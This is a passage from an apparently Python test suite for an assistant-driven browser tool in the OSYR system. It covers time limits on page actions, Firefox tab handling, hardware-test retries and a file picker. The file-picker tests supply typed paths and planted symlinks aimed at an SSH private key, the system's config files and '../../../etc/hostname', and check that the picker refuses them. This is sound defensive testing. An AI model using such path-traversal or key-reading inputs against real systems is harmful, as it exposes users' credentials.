            r = fn(*a, **kw)
        except app.BrowserError as e:
            return e.code
        return getattr(r, "code", r)

    check("the two limits of a call under the host's 30 s, and every act inside them", app.CALL_WAIT == 25
          and app.HARD_WAIT == 28 and max(app.FX_LINK_WAIT + app.FX_BUSY_WAIT, app.WINDOW_WAIT, app.SHOW_WAIT,
                                         app.ENGINE_END, app.ASK_WAIT + 2 + app.PRESS_SETTLE) <= 16)

    close_all()
    log = os.path.join(HOME, "requests.jsonl")
    os.environ["FAKE_REQUESTS"] = log
    try:
        first = app.open_("https://shop.example/", new_tab=True)
    finally:
        del os.environ["FAKE_REQUESTS"]
    check("(the page for the cases of acting is open)", first.ok, (first.code, first.hint))
    tab = app.current_tab()
    page = app.on_show(tab)[0]
    before = lines(log)
    cogctls = lines(os.environ["FAKE_COGCTL"])
    with used(app.HARD_WAIT - 8):   # (8 s to the hard limit: under a press's 10)
        r = code(app.ask, page, {"op": "press", "n": 6, "ticket": "x"})
    check("press with too little time left: not answering, and nothing reaches the page", r == "PAGE_NOT_ANSWERING"
          and '"press!"' not in lines(log)[len(before):], (r, lines(log)[len(before):]))
    with used(app.HARD_WAIT - 4):
        got = [code(app.ask, page, {"op": "fill", "n": 4, "text": "a"}),
               code(app.remote, tab, "open", "https://shop.example/login"),
               code(app.cog_tabs, "close", 1, False), code(app.cog_tabs, "switch", 1, False),
               code(app.fx_control, "close", tab="f1")]
        kept = len(app.load_tabs()["tabs"])
        check("fill, navigation, closing and switching a tab: none done with 4 s left",
              got == ["PAGE_NOT_ANSWERING"] * 5 and kept == 1 and '"fill"' not in lines(log)[len(before):]
              and lines(os.environ["FAKE_COGCTL"]) == cogctls, (got, kept, lines(log)[len(before):]))
        r = code(app.start_tab, "https://shop.example/")
        check("and no new engine is started", r == "BROWSER_NOT_OPEN" and len(app.load_tabs()["tabs"]) == 1, r)
    sent = []
    real_control = app.control
    app.control = lambda req, timeout=5, cut=True: sent.append((timeout, cut)) or {"ok": True, "answer": {"ok": True}}
    with used(app.CALL_WAIT - 10.5):
        app.ask(page, {"op": "press", "n": 6, "ticket": "x"})
    app.control = real_control
    check("once sent, a press is waited for whole", sent == [(app.ASK_WAIT + 2, False)], sent)

    old = ("p", {"ok": True, "url": "https://old.example/", "stamp": 1, "state": "complete"})
    real_on_show = app.on_show
    app.on_show = lambda t=None: old
    with used(19):
        r = code(app.settled, tab, old[1])
    check("19 s used and the page did not change: not ready, never the old page as the new one",
          r == "PAGE_NOT_READY", r)
    with used(app.CALL_WAIT):
        r = code(app.settled, tab, {"url": "https://other.example/", "stamp": 0})
    check("a page that did change is given", r == old, r)
    check("with the whole wait, the page that did not change is given as before",
          app.settled(tab, old[1], wait=0.3) == old)
    app.on_show = real_on_show

    real_read, real_gone = app.read_page, app.engine_gone

    def unread(tab=None, more=False):
        raise app.BrowserError("PAGE_NOT_ANSWERING", "The page does not answer.", {"error": "late"})
    app.read_page = unread
    check("after an open, a reader that has not answered: not ready", code(app.arrived, tab) == "PAGE_NOT_READY")
    app.engine_gone = lambda t: True
    check("after an open, an engine that died: the browser is not open, never try again",
          code(app.arrived, tab) == "BROWSER_NOT_OPEN")
    app.read_page, app.engine_gone = real_read, real_gone

    # The other browser: its view is never cut (a missed answer would read as cog), and an open with no time left for
    # the page still looks at Firefox and says its tab stayed behind
    cuts = []
    app.control = lambda req, timeout=5, cut=True: cuts.append(cut) or {"ok": False, "error": "TIMEOUT"}
    app.firefox_on = lambda: True
    with used(app.CALL_WAIT):
        r = code(app.fx_view)
    check("Firefox's view is asked whole even with no time left, and no answer is never cog",
          r == "PAGE_NOT_ANSWERING" and cuts == [False], (r, cuts))
    app.control = real_control

    ran, saved = [], {}
    fakes = dict(firefox_is_browser=lambda: True, by_assistant=lambda: True, keep_falken=lambda: False,
                 fx_started=lambda stay=False: ({"pid": 4242, "current": "f1", "tabs": []}, True),
                 fx_create=lambda url: ("f2", False), sway_ready=lambda: True, sway_run=ran.append,
                 desktop_fields=lambda pid, settle=None: {})

    def late(tab, before=None, wait=20, keep=5):
        raise app.BrowserError("PAGE_NOT_READY", "The page has not come yet: try browser.read in a moment.")
    fakes["settled"] = late
    for name, fn in fakes.items():
        saved[name] = getattr(app, name)
        setattr(app, name, fn)
    r = app.open_("https://shop.example/")
    check("Firefox just started, its page not come in time: not ready, Firefox looked at, the tab said behind",
          r.code == "PAGE_NOT_READY" and app.FX_BEHIND in r.hint and ran == ["[pid=4242] focus"]
          and app.load_tabs().get("fx_behind") == "f2", (r.code, r.hint, ran))

    def refused(url):
        e = app.not_answering("BUSY")
        e.refused = True
        raise e
    app.fx_create = refused
    ran.clear()
    r = app.open_("https://shop.example/")
    check("no time for the new tab: Firefox looked at, and the next open makes a new one",
          r.code == "PAGE_NOT_ANSWERING"
          and ran == ["[pid=4242] focus"] and app.load_tabs().get("fx_fresh") is True, (r.code, ran))
    for name, fn in saved.items():
        setattr(app, name, fn)
    st = app.load_tabs()
    st.pop("fx_fresh", None)
    st.pop("fx_behind", None)
    app.save_tabs(st)

    # A link that is there but slow is not "not installed"
    real_left = app.left
    app.control = lambda req, timeout=5, cut=True: (_ for _ in ()).throw(OSError("slow"))
    app.left = lambda wait, keep=0: 0.3
    with used(app.CALL_WAIT):
        r = code(app.ensure_link)
    check("a running link that does not answer in the call's time: not answering, not 'not installed'",
          r == "PAGE_NOT_ANSWERING", r)
    app.control, app.left = real_control, real_left
    close_all()


def call_deadline_refusals():
    """What is refused for lack of time is said as not done, never as a page coming: after each kind of refusal the
    page, the tabs and what reached the engine are as they were, and the next read is the page from before. And the two
    limits: a Firefox that took long to start still gets its new tab."""
    spec = importlib.util.spec_from_file_location(
        "browser_app_refusals", os.path.join(OVERLAY, "lib", "falken", "apps", "browser", "browser_app.py"))
    app = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(app)
    close_all()
    log = os.path.join(HOME, "refusals.jsonl")
    os.environ["FAKE_REQUESTS"] = log
    try:
        app.open_("https://shop.example/", new_tab=True)
        app.open_("https://shop.example/login", new_tab=True)
    finally:
        del os.environ["FAKE_REQUESTS"]
    before = app.read()
    ids = [t["id"] for t in app.load_tabs()["tabs"]]
    cogctls = lines(os.environ["FAKE_COGCTL"])
    full = app.HARD_WAIT
    check("(two tabs, the sign-in page on show)", before.ok and len(ids) == 2, (before.code, ids))

    for what, code, fn in (
            ("a fill", "PAGE_NOT_ANSWERING", lambda: app.fill(1, "a@b.example")),
            ("a press", "PAGE_NOT_ANSWERING", lambda: app.press(4, ticket="x")),
            ("an address in the same tab", "PAGE_NOT_ANSWERING", lambda: app.open_("https://shop.example/")),
            ("a new tab", "BROWSER_NOT_OPEN", lambda: app.open_("https://shop.example/", new_tab=True)),
            ("closing a tab", "PAGE_NOT_ANSWERING", lambda: app.tabs(close=2)),
            ("switching tabs", "PAGE_NOT_ANSWERING", lambda: app.tabs(switch=1))):
        app.HARD_WAIT = 4
        r = fn()
        app.HARD_WAIT = full
        after = app.read()
        state = app.load_tabs()
        check(f"no time for {what}: said as not done, and everything is as before", r.code == code
              and [t["id"] for t in state["tabs"]] == ids and state["current"] == ids[1] and after.ok
              and after.data["url"] == before.data["url"] and lines(os.environ["FAKE_COGCTL"]) == cogctls
              and not [x for x in lines(log) if x in ('"fill"', '"press!"')], (r.code, r.hint, after.code, state))

    real = dict(control=app.control, show_tab=app.show_tab)
    saved_at_show = []
    app.show_tab = lambda tab, switch=True: saved_at_show.append([t["id"] for t in app.load_tabs()["tabs"]])
    app.tabs(close=2)
    check("a closed tab leaves the list as soon as its engine ends, before the next one is shown",
          saved_at_show[:1] == [ids[:1]], saved_at_show)
    app.show_tab = real["show_tab"]

    busy = []
    app.control = lambda req, timeout=5, cut=True: busy.append(time.monotonic()) or {"ok": False, "error": "BUSY"}
    t0 = time.monotonic()
    app.fx_request({"op": "firefox", "tabs": "close"})
    check("a busy Firefox is asked again only within FX_BUSY_WAIT of the first request",
          len(busy) > 1 and busy[-1] - t0 <= app.FX_BUSY_WAIT + 0.3, [t - t0 for t in busy])

    view = {"pid": 4242, "current": "f1", "tabs": []}
    made = []

    def link(req, timeout=5, cut=True):
        made.append((req.get("tabs"), timeout))
        return {"ok": True, "answer": {"ok": True, "tab": "f2", "active": True}}

    def slow_start(stay=False):
        app._CALL[0]["until"] -= 14   # (14 s used by Firefox starting)
        return view, True
    page = {"ok": True, "url": "https://shop.example/", "title": "Shop", "text": "Welcome", "items": []}
    app.control = link
    app.firefox_on = app.firefox_is_browser = app.by_assistant = lambda: True
    app.keep_falken = lambda: False
    app.may = lambda tab, kind: True   # (this request may act on the tab: tests/grant_cases.py has the refusals)
    app.fx_started = slow_start
    app.settled = lambda tab, before=None, wait=20, keep=5: ("p", page)
    app.read_page = lambda tab=None, more=False: page
    app.sway_ready = lambda: False
    app.desktop_fields = lambda pid, settle=None: {}
    r = app.open_("https://shop.example/")
    check("a Firefox that took 14 s to start still gets its new tab, waited for whole (14 + 12 is under 28)",
          r.ok and r.data["url"] == "https://shop.example/" and made == [("create", app.FX_LINK_WAIT)],
          (r.code, r.hint, made))

    st = app.load_tabs()
    st["fx_behind"] = "f9"
    app.save_tabs(st)
    made.clear()
    app.fx_started = lambda stay=False: (view, False)
    app.on_show = lambda tab=None: ("p", page)
    app.HARD_WAIT = 4
    r = app.open_("https://shop.example/cart")
    check("a refused go in Firefox: said as not done, nothing sent, the warning about the tab behind kept",
          r.code == "PAGE_NOT_ANSWERING" and made == [] and app.load_tabs().get("fx_behind") == "f9",
          (r.code, made, app.load_tabs()))
    st = app.load_tabs()
    st.pop("fx_behind", None)
    app.save_tabs(st)
    close_all()


def hwtest_first_start():
    """osyr-hwtest's pages after the open said PAGE_NOT_READY (each new tab's engine took longer than the open's 20 s
    to start: QEMU without KVM, 15 and 16 Dec 2026): they are read again, as the answer says, and only a page still
    coming is waited for. web-open, the cookie page and the media page."""
    loader = importlib.machinery.SourceFileLoader("osyr_hwtest_t", os.path.join(OVERLAY, "bin", "osyr-hwtest"))
    hw = types.ModuleType(loader.name)
    loader.exec_module(hw)
    hw.READ_EVERY = 0
    hw.AUTO = True
    hw.time = types.SimpleNamespace(time=__import__("time").time, sleep=lambda secs: None)  # (its own waits: none here)

    class Past(Exception):
        pass

    def past():
        raise Past()

    def run(answers, ready_wait=30, step=None, test="web-open"):
        calls = []

        def osyr_json(*args, timeout=60):
            calls.append(args[:2])
            return answers.pop(0)
        hw.results.clear()
        hw.READY_WAIT = ready_wait
        hw.osyr_json, hw.tab_count, hw.falken_tabs, hw.sway_windows = osyr_json, lambda: 0, lambda keep: None, past
        try:
            with contextlib.redirect_stdout(io.StringIO()):
                (step or hw.t_web)()
        except Past:
            pass
        got = [r for r in hw.results if r["test"] == test]
        return (got[0]["state"], got[0]["detail"]) if got else (None, ""), calls

    page = {"ok": True, "code": "OK", "data": {"text": "OSYR, an operating system", "url": hw.WEB_URL}}
    before_it = {"ok": True, "code": "OK", "data": {"text": "OSYR, an operating system", "url": "https://old.example/"}}
    (state, detail), calls = run([before_it])
    check("hwtest web-open: the words of another address do not count", state == "fail", (state, detail))
    want_url = hw.WEB_URL
    check("hwtest: the page's address is the one opened (host and the start of the path)",
          hw.there(page, want_url) and not hw.there(before_it, want_url) and not hw.there({"data": {}}, want_url)
          and not hw.there({"data": {"url": "https://ccmai.org/other"}}, "https://ccmai.org/osyr/")
          and hw.there({"data": {"url": "http://localhost:1/x.html?s=3"}}, "http://127.0.0.1:1/x.html?s=1"))
    late = {"ok": False, "code": "PAGE_NOT_READY", "data": {}}
    (state, detail), calls = run([late, {"ok": False, "code": "PAGE_NOT_ANSWERING", "data": {}}, page])
    check("hwtest web-open: a page not answering yet is read again too",
          state == "ok" and len(calls) == 3, (state, detail, calls))
    (state, detail), calls = run([late, late, page])
    check("hwtest web-open: a first start slower than the open's wait reads again until the page comes, and says so",
          state == "ok" and "PAGE_NOT_READY after" in detail
          and calls == [("browser", "open"), ("browser", "read"), ("browser", "read")], (state, detail, calls))
    (state, detail), calls = run([page])
    check("hwtest web-open: a page that comes in the open is not read again",
          state == "ok" and "PAGE_NOT_READY" not in detail and calls == [("browser", "open")], (state, detail, calls))
    gone = {"ok": False, "code": "BROWSER_NOT_OPEN", "data": {}}
    (state, detail), calls = run([late, gone, page])
    check("hwtest web-open: an engine that ended fails at once (not waited for)",
          state == "fail" and "BROWSER_NOT_OPEN" in detail and len(calls) == 2, (state, detail, calls))
    error_page = {"ok": True, "code": "OK", "data": {"text": "Could not connect: the network is unreachable",
                                                    "url": hw.WEB_URL}}
    (state, detail), calls = run([late, error_page], ready_wait=0)
    check("hwtest web-open: an error page after the wait still fails, with its words",
          state == "fail" and "network is unreachable" in detail, (state, detail, calls))
    (state, detail), calls = run([late, late], ready_wait=0)
    check("hwtest web-open: a page that never comes fails, with the time it was given",
          state == "fail" and "PAGE_NOT_READY" in detail and "PAGE_NOT_READY after" in detail, (state, detail, calls))

    def said(text, items=(), page="media.html"):
        return {"ok": True, "code": "OK", "data": {"text": text, "items": list(items),
                                                   "url": f"http://127.0.0.1:1/{page}"}}
    xsite = lambda: hw.t_web_cross_site("http://127.0.0.1:1/xsite.html?s=1")  # noqa: E731
    cut = "wl_display#1: error 0: invalid object 12"
    hw.engine_display_errors = lambda: []
    (state, detail), calls = run([said("XSITE-STEP-1", page="xsite.html?s=1"), said("XSITE-STEP-2", page="xsite.html?s=1"), said("XSITE-DONE", page="xsite.html?s=1")], step=xsite,
                                 test="web-cross-site")
    check("hwtest web-cross-site: the page's own trip across sites is read until its last page",
          state == "ok" and [c[1] for c in calls] == ["open", "read", "read"], (state, detail, calls))
    logs = [[cut], [cut, cut]]
    hw.engine_display_errors = lambda: logs.pop(0)
    (state, detail), calls = run([said("XSITE-STEP-1", page="xsite.html?s=1"), said("XSITE-STEP-1", page="xsite.html?s=1")], ready_wait=0, step=xsite,
                                 test="web-cross-site")
    check("hwtest web-cross-site: a tab stuck on the first page fails, with the engine's new display error",
          state == "fail" and "XSITE-STEP-1" in detail and "invalid object 12" in detail, (state, detail, calls))
    logs = [[cut], [cut]]
    hw.engine_display_errors = lambda: logs.pop(0)
    (state, detail), calls = run([said("XSITE-DONE", page="xsite.html?s=1")], step=xsite, test="web-cross-site")
    check("hwtest web-cross-site: a display error from before the test does not count", state == "ok", (state, detail))
    page = hw.XSITE_HTML
    check("hwtest web-cross-site: the page goes to the other site (localhost), back, and there again",
          "'http://localhost:' + location.port" in page and "history.back()" in page
          and "e.persisted || nav === 'back_forward'" in page and "XSITE-DONE" in page)
    cookie = lambda: hw.t_web_cookie("http://127.0.0.1:1/cookie.html", 0)  # noqa: E731
    (state, detail), calls = run([late, late, said("COOKIE-SET", page="cookie.html"), late, said("COOKIE-KEPT", page="cookie.html")], step=cookie,
                                 test="web-cookie")
    check("hwtest web-cookie: both openings of the test page are read again until its script has run",
          state == "ok" and [c[1] for c in calls] == ["open", "read", "read", "open", "read"], (state, detail, calls))
    (state, detail), calls = run([late, late], ready_wait=0, step=cookie, test="web-cookie")
    check("hwtest web-cookie: a test page that never comes is said, with its answer and the time",
          state == "warn" and "did not run: PAGE_NOT_READY" in detail and "s;" in detail, (state, detail, calls))
    media = lambda: hw.t_web_media_page("http://127.0.0.1:1/media.html")  # noqa: E731
    playing = said('CODECS {"h264": "probably", "aac": "probably"} VIDEO t=3.0 w=640 audio not played',
                   ["3 button: Play sound"])
    states = lambda test: [(r["state"], r["detail"]) for r in hw.results if r["test"] == test]  # noqa: E731
    (state, detail), calls = run([late, said("video ..."), playing, playing], step=media, test="web-video")
    check("hwtest web-video: the media page is read again until its script has run; with nobody there (--auto) the "
          "sound is skipped as needing a person's click, and nothing is pressed",
          state == "ok" and "page " in detail and states("web-audio") == [("skip", "not tested: it needs a person's click")]
          and [c[1] for c in calls] == ["open", "read", "read", "read"], (state, detail, hw.results, calls))
    starting = said('CODECS {"h264": "probably", "aac": "probably"}\n\nVIDEO t=0.0 w=0\n\naudio not played',
                    ["3 button: Play sound"])
    hw.MEDIA_WAIT = 0
    (state, detail), calls = run([playing, starting], step=media, test="web-video")
    check("hwtest web-video: a video that never starts fails after the wait, its page's words on one line",
          state == "fail" and "VIDEO t=0.0 w=0 audio not played" in detail and "\n" not in detail, (state, detail, calls))
    hw.MEDIA_WAIT = 30
    # a person there: they are told what to click, the click is waited for, then the usual question
    hw.AUTO, hw.sys = False, types.SimpleNamespace(stdin=types.SimpleNamespace(isatty=lambda: True))
    asked, real_ask, real_time = [], hw.ask, hw.time
    hw.ask = lambda q: asked.append(q) or True
    idle, clicked = said("audio not played"), said("AUDIO clicked")

    def sound(*reads):
        clock = [0.0]  # (the case's own clock: every look at the page is 2.5 s)
        hw.time = types.SimpleNamespace(time=lambda: clock[0], sleep=lambda secs: clock.__setitem__(0, clock[0] + secs))
        del asked[:]
        out = io.StringIO()
        real_print = hw.__dict__.get("print")
        hw.print = lambda *a, **k: out.write(" ".join(map(str, a)) + "\n")
        (state, detail), calls = run(list(reads), step=hw.t_web_sound, test="web-audio")
        del hw.print
        if real_print:
            hw.print = real_print
        return state, detail, calls, out.getvalue()
    state, detail, calls, out = sound(idle, idle, clicked, said("AUDIO t=1.2"))
    check("hwtest web-audio: the person is told to click Play sound, the click is waited for, then asked if heard",
          state == "ok" and "click the button “Play sound”" in out and states("web-sound")[0][0] == "ok"
          and len(asked) == 1 and all(c == ("browser", "read") for c in calls), (state, detail, out, calls))
    hw.CLICK_WAIT = 10
    state, detail, calls, out = sound(*[idle] * 4)
    check("hwtest web-audio: nobody clicks in time: skipped as not clicked, not a failed sound, no question",
          state == "skip" and "was not clicked within 10 s" in detail and not asked and len(calls) == 4, (state, detail, calls))
    state, detail, calls, out = sound(said("AUDIO blocked NotAllowedError"))
    check("hwtest web-audio: a sound the browser blocks fails at once, with the page's reason",
          state == "fail" and "AUDIO blocked NotAllowedError" in detail and len(calls) == 1 and not asked, (state, detail, calls))
    state, detail, calls, out = sound(*[clicked] * 9)
    check("hwtest web-audio: clicked, and the sound never starts: a failure",
          state == "fail" and "after the click" in detail and len(calls) == 9 and not asked, (state, detail, calls))
    hw.AUTO, hw.ask, hw.time, hw.sys = True, real_ask, real_time, sys
    (state, detail), calls = run([late, gone], step=media, test="web-video")
    check("hwtest web-video: an engine that ended while the media page came fails at once",
          state == "fail" and "BROWSER_NOT_OPEN" in detail and len(calls) == 2, (state, detail, calls))


def file_pick():
    """osyr-file-pick (cog's 0010 starts it for a page's file button): run with a stand-in menu that answers from a
    list, over a made-up home."""
    picker = os.path.join(OVERLAY, "bin", "osyr-file-pick")
    with tempfile.TemporaryDirectory() as t:
        home = os.path.realpath(os.path.join(t, "home"))
        for d in ("Downloads", "Documents", "Pictures/Screenshots", "Music", ".ssh", ".config/osyr", "Zeta"):
            os.makedirs(os.path.join(home, d))
        for f, body in (("Pictures/Screenshots/shot 1.png", b"\x89PNG"), ("Documents/cv.pdf", b"%PDF"),
                        ("Documents/notes.txt", b"n"), ("Downloads/a.zip", b"z"), (".ssh/id_ed25519", b"KEY"),
                        (".config/osyr/settings.json", b"{}"), (".bashrc", b"x"), ("Documents/.hidden.png", b"h"),
                        ("Documents/vault.kdbx", b"KEY")):
            with open(os.path.join(home, f), "wb") as fh:
                fh.write(body)
        os.symlink(os.path.join(home, ".ssh", "id_ed25519"), os.path.join(home, "Documents", "key-link"))
        os.symlink("/etc/hostname", os.path.join(home, "Documents", "outside"))
        menu = os.path.join(t, "wmenu")
        with open(menu, "w") as fh:  # answers the first line of $FAKE_ANSWERS (ESC or none left: Esc), notes its input
            fh.write('#!/bin/sh\n{ printf "== %s\\n" "$*"; cat; } >>"$FAKE_MENU"\n'
                     'a=$(head -n 1 "$FAKE_ANSWERS"); sed -i 1d "$FAKE_ANSWERS"\n'
                     'case "$a" in ""|ESC) exit 1 ;; esac\nprintf "%s\\n" "$a"\n')
        os.chmod(menu, 0o755)

        def pick(answers, *args, extra=None):
            with open(os.path.join(t, "answers"), "w") as fh:
                fh.write("".join(a + "\n" for a in answers))
            log = os.path.join(t, "menu.log")
            if os.path.exists(log):
                os.remove(log)
            env = dict(os.environ, HOME=home, OSYR_MENU=menu, FAKE_MENU=log, FAKE_ANSWERS=os.path.join(t, "answers"),
                       **(extra or {}))
            code = ("import runpy, sys; sys.path.insert(0, sys.argv[1]); sys.argv = sys.argv[2:]; "
                    "runpy.run_path(sys.argv[0], run_name='__main__')")
            r = subprocess.run([sys.executable, "-I", "-c", code, LIB, picker, *args], env=env, capture_output=True,
                               timeout=60)
            shown = open(log).read() if os.path.exists(log) else ""
            return r.returncode, r.stdout, shown, r.stderr.decode()

        rc, out, shown, err = pick(["Pictures/Screenshots/", "shot 1.png", "Send this file to the page"],
                                   "--accept", "image/*")
        first = shown.split("\n")
        check("file picker: starts in the home with Downloads, Documents, Pictures/Screenshots first; a file is "
              "confirmed with its full path; only that path comes out, nul-ended",
              rc == 0 and out == os.fsencode(os.path.join(home, "Pictures/Screenshots/shot 1.png")) + b"\0"
              and first[1:4] == ["Downloads/", "Documents/", "Pictures/Screenshots/"]
              and "    " + os.path.join(home, "Pictures/Screenshots/shot 1.png") in shown
              and "Send to the page?" in shown, (rc, out, shown, err))
        check("file picker: no hidden files and none of the places kept out of reach (keys, OSYR's own), not even "
              "through a link; nothing outside the home",
              ".ssh" not in shown and ".config" not in shown and ".bashrc" not in shown and ".hidden" not in shown
              and "vault.kdbx" not in shown and "key-link" not in shown and "outside" not in shown, shown)
        rc, out, shown, _ = pick(["Documents/", "ESC"])
        check("file picker: Esc cancels, nothing comes out", rc == 0 and out == b"", (rc, out))
        rc, out, shown, _ = pick(["Documents/", "cv.pdf", "Back", "ESC"])
        check("file picker: Back at the confirmation sends nothing", rc == 0 and out == b"", (rc, out))
        rc, out, shown, _ = pick(["~/.ssh/id_ed25519", os.path.join(home, ".config/osyr/settings.json"),
                                  "/etc/hostname", "../../../etc/hostname", "ESC"])
        check("file picker: a typed path to a hidden place or outside the home is not taken",
              rc == 0 and out == b"" and "Send to the page?" not in shown, (out, shown))
        rc, out, shown, _ = pick(["Documents/", "  cv.pdf", "  notes.txt", "* cv.pdf", "  cv.pdf",
                                  "[ Send the 2 chosen files ]", "Send these 2 files to the page"], "--multiple")
        check("file picker --multiple: files chosen are marked and can be unchosen; the confirmation lists each full "
              "path", rc == 0 and out.split(b"\0")[:-1] == [os.fsencode(os.path.join(home, "Documents/notes.txt")),
                                                            os.fsencode(os.path.join(home, "Documents/cv.pdf"))]
              and "* notes.txt" in shown, (out, shown))
        # names made to look like a mark or the send line: each line is still one thing
        os.makedirs(os.path.join(home, "Clash"))
        for f in ("x.txt", "* x.txt", "[ Send the 1 chosen file ]"):
            with open(os.path.join(home, "Clash", f), "wb") as fh:
                fh.write(b"c")
        rc, out, shown, _ = pick(["Clash/", "  x.txt", "  * x.txt", "  [ Send the 1 chosen file ]", "* x.txt",
                                  "[ Send the 2 chosen files ]", "Send these 2 files to the page"], "--multiple")
        check("file picker --multiple: a file named like a chosen mark or like the send line is only that file "
              "(files' lines start with '* ' or two spaces, a name never with a space)",
              rc == 0 and out.split(b"\0")[:-1] == [os.fsencode(os.path.join(home, "Clash/* x.txt")),
                                                    os.fsencode(os.path.join(home, "Clash/[ Send the 1 chosen file ]"))]
              and "* * x.txt" in shown, (out, shown))
        rc, out, shown, _ = pick(["Documents/", "cv.pdf", "Back", "notes.txt", "Send this file to the page"])
        check("file picker without --multiple: one file only, the one confirmed (Back returns to the folder)",
              out == os.fsencode(os.path.join(home, "Documents/notes.txt")) + b"\0", out)
        rc, out, shown, err = pick([], "--folder")
        check("file picker: any other option is refused", rc == 2 and out == b"", (rc, err))
        rc, out, shown, _ = pick(["Documents/", "ESC"], "--accept", "application/pdf,.txt")
        docs = shown.split("== ")[2].split("\n")[1:]
        check("file picker: the page's types are a hint (those files first), the others still offered",
              docs[:3] == ["../", "cv.pdf", "notes.txt"] and "vault.kdbx" not in docs, docs)


def main():
    try:
        ungated_link()
        commands()
        by_hand()
        chat = tools()
        sess = addresses(chat)
        tainted(chat, sess)
        tabs_taint(chat, sess)
        firefox_read(chat, sess)
        word_cases()
        judged()
        follow_links(chat)
        follow_after_read(chat)
        general_addresses(chat)
        tabs_ticket(chat)
        downloads(chat)
        on_show_choice()
        sway_tabs()
        late_answers()
        call_deadline()
        call_deadline_acts()
        call_deadline_refusals()
        image()
        file_pick()
    finally:
        close_all()
        end_link()
    print(f"{TOTAL - len(FAILED)}/{TOTAL} passed")
    return 1 if FAILED else 0


if __name__ == "__main__":
    sys.exit(main())
